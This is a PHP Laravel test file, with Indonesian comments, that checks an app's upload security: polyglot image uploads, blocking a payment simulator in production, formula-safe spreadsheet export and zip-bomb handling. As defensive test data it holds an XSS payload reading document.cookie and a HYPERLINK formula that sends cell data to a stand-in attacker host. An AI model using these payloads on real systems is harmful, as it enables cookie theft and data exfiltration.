<?php

namespace Tests\Feature;

use App\Exports\ArrayExport;
use App\Models\Document;
use App\Models\Payment;
use App\Models\User;
use App\Services\FileStorage;
use App\Services\Payment\SimulatorGateway;
use App\Support\BerkasArchive;
use App\Support\SpreadsheetSafe;
use Illuminate\Foundation\Testing\RefreshDatabase;
use Illuminate\Http\UploadedFile;
use Illuminate\Support\Facades\Storage;
use PhpOffice\PhpSpreadsheet\Cell\DataType;
use PhpOffice\PhpSpreadsheet\Spreadsheet;
use Tests\TestCase;

/**
 * Audit keamanan unggahan 18/12/2026: ekstensi file ditentukan dari isi (bukan nama kiriman),
 * simulator pembayaran tidak bisa dipakai di produksi, ekspor Excel/CSV anti formula injection, zip bomb.
 */
class UploadSecurityTest extends TestCase
{
    use RefreshDatabase;

    /** JPEG asli + skrip HTML di belakangnya (polyglot) dengan nama pilihan penyerang */
    private function polyglot(string $name): UploadedFile
    {
        $img = imagecreatetruecolor(20, 20);
        ob_start();
        imagejpeg($img);
        $bytes = ob_get_clean().'<html><script>alert(document.cookie)</script></html>';
        $path = tempnam(sys_get_temp_dir(), 'poly');
        file_put_contents($path, $bytes);

        return new UploadedFile($path, $name, null, null, true);
    }

    public function test_file_publik_tidak_pernah_tersimpan_dengan_ekstensi_html_atau_svg(): void
    {
        Storage::fake('public');
        foreach (['evil.html', 'evil.svg', 'evil.htm', 'evil.js', 'evil.pht'] as $name) {
            $file = $this->polyglot($name);
            $this->assertTrue(validator(['f' => $file], ['f' => 'image|max:2048'])->passes(), 'validasi Laravel memang meloloskan '.$name);

            $path = FileStorage::storePublic($file, 'packages', 'cover');
            $this->assertStringEndsWith('.jpg', $path, $name.' harus disimpan sebagai .jpg');
        }
    }

    public function test_dokumen_privat_memakai_ekstensi_dari_isi_file(): void
    {
        Storage::fake('local');
        $u = User::factory()->create();
        $this->actingAs($u)->post(route('customer.documents.store'), ['type' => Document::JAMAAH_TYPES[0], 'file' => $this->polyglot('paspor.html')])
            ->assertSessionHasNoErrors();

        $doc = Document::first();
        $this->assertStringEndsWith('.jpg', $doc->file_name);
        $this->assertSame('image/jpeg', $doc->mime);
    }

    public function test_simulator_pembayaran_ditolak_di_produksi(): void
    {
        $this->app['env'] = 'production';
        config(['payment.gateway' => 'simulator', 'payment.simulator.secret' => 'local-simulator-secret']);
        $this->assertFalse(SimulatorGateway::allowed());

        $body = json_encode(['event_id' => 'x', 'external_id' => 'PAY-1', 'amount' => 1, 'status' => 'PAID']);
        $this->call('POST', route('webhooks.payment', 'simulator'), [], [], [], ['CONTENT_TYPE' => 'application/json',
            'HTTP_X_SIMULATOR_SIGNATURE' => SimulatorGateway::sign($body)], $body)->assertNotFound();

        // diizinkan eksplisit tapi secret masih bawaan → tetap ditolak; secret acak → boleh (server demo)
        config(['payment.simulator.allow_production' => true]);
        $this->assertFalse(SimulatorGateway::allowed());
        config(['payment.simulator.secret' => 'acak-'.str_repeat('x', 32)]);
        $this->assertTrue(SimulatorGateway::allowed());
    }

    public function test_ekspor_excel_dan_csv_tidak_menjalankan_rumus_dari_input_pelanggan(): void
    {
        $sheet = (new Spreadsheet)->getActiveSheet();
        $binder = new ArrayExport([], []);
        $evil = '=HYPERLINK("http://penyerang/?d="&A1,"Klik")';
        $binder->bindValue($sheet->getCell('A1'), $evil);
        $binder->bindValue($sheet->getCell('A2'), 1500000);
        $binder->bindValue($sheet->getCell('A3'), 'Siti Aminah');

        $this->assertSame(DataType::TYPE_STRING, $sheet->getCell('A1')->getDataType());
        $this->assertSame($evil, $sheet->getCell('A1')->getValue());
        $this->assertSame(DataType::TYPE_NUMERIC, $sheet->getCell('A2')->getDataType());

        $this->assertSame(["'=1+1", "'@SUM(A1)", 'Budi', -5, '+6281234'], SpreadsheetSafe::csvRow(['=1+1', '@SUM(A1)', 'Budi', -5, '+6281234']));
    }

    public function test_zip_bomb_tidak_diekstrak(): void
    {
        Storage::fake('local');
        $u = User::factory()->create();
        $zipPath = tempnam(sys_get_temp_dir(), 'zb');
        $zip = new \ZipArchive;
        $zip->open($zipPath, \ZipArchive::OVERWRITE);
        $zip->addFromString('besar.pdf', str_repeat("\0", BerkasArchive::MAX_ENTRY_BYTES + 1024)); // terkompresi jadi kecil
        $zip->addFromString('paspor.jpg', 'kecil');
        $zip->close();

        $doc = FileStorage::storeDocument(new UploadedFile($zipPath, 'berkas.zip', null, null, true), $u, 'berkas_visa', [], $u);
        $this->assertStringEndsWith('.zip', $doc->file_name);

        $this->assertNull(BerkasArchive::read($doc, 'besar.pdf'));
        $this->assertSame('kecil', BerkasArchive::read($doc, 'paspor.jpg')[0]);
        $this->assertFalse(collect(BerkasArchive::entries($doc))->firstWhere('name', 'besar.pdf')['previewable']);
    }
}
